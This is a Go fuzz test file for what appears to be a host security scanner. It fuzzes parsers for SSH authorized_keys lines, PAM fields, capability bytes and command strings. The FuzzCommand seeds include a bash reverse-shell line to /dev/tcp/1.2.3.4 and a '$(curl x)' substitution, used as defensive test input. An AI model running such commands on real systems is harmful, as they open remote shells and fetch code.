package checks

import (
	"strings"
	"testing"

	"github.com/ashvinctrl/yantra/internal/heur"
)

// The parsers read files an attacker controls. None of them may panic or
// hang on any input.

func FuzzAuthorizedKey(f *testing.F) {
	f.Add(`command="echo \"a b\", c",from="10.0.0.1" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIHJKiJf4vxPnoPCfv82Oxav309Eoge6vgId1H0CdW2k x`)
	f.Add(`ssh-rsa AAAA`)
	f.Add(`"unterminated ssh-ed25519 AAAA`)
	f.Add(`ssh-ed25519 AAAAB3NzaC1yc2E=`)
	f.Fuzz(func(t *testing.T, line string) {
		opts, _, blob, _, ok := parseAuthorizedKey(line)
		if ok {
			_ = fingerprint(blob)
			_ = optionValue(opts, "command")
			_ = optionValue(opts, "environment")
		}
	})
}

func FuzzPAMFields(f *testing.F) {
	f.Add("auth [success=1 default=ignore] pam_unix.so nullok")
	f.Add("auth ]][[ x")
	f.Fuzz(func(t *testing.T, line string) {
		for _, fl := range pamFields(line) {
			if fl == "" {
				t.Fatalf("empty field from %q", line)
			}
		}
	})
}

func FuzzCaps(f *testing.F) {
	f.Add([]byte{0x01, 0, 0, 0x02, 0x80, 0x20, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0})
	f.Add([]byte{0, 0, 0, 3})
	f.Fuzz(func(t *testing.T, b []byte) {
		if c, ok := parseCaps(b); ok {
			_ = c.String()
		}
	})
}

func FuzzCommand(f *testing.F) {
	f.Add(`bash -c 'bash -i >& /dev/tcp/1.2.3.4/1 0>&1'`)
	f.Add(`nice -n -u -c`)
	f.Add(`timeout`)
	f.Add(`sudo -u`)
	f.Add(`"$(curl x)"`)
	f.Fuzz(func(t *testing.T, cmd string) {
		heur.Text(cmd)
		for _, p := range heur.Paths(cmd) {
			if !strings.HasPrefix(p, "/") {
				t.Fatalf("relative path %q from %q", p, cmd)
			}
		}
		heur.FirstWord(cmd)
		heur.ScriptArg(cmd)
		expandSSHPath(cmd, "/home/u", "u")
		unescapedPercent(cmd)
		unescapeMount(cmd)
	})
}
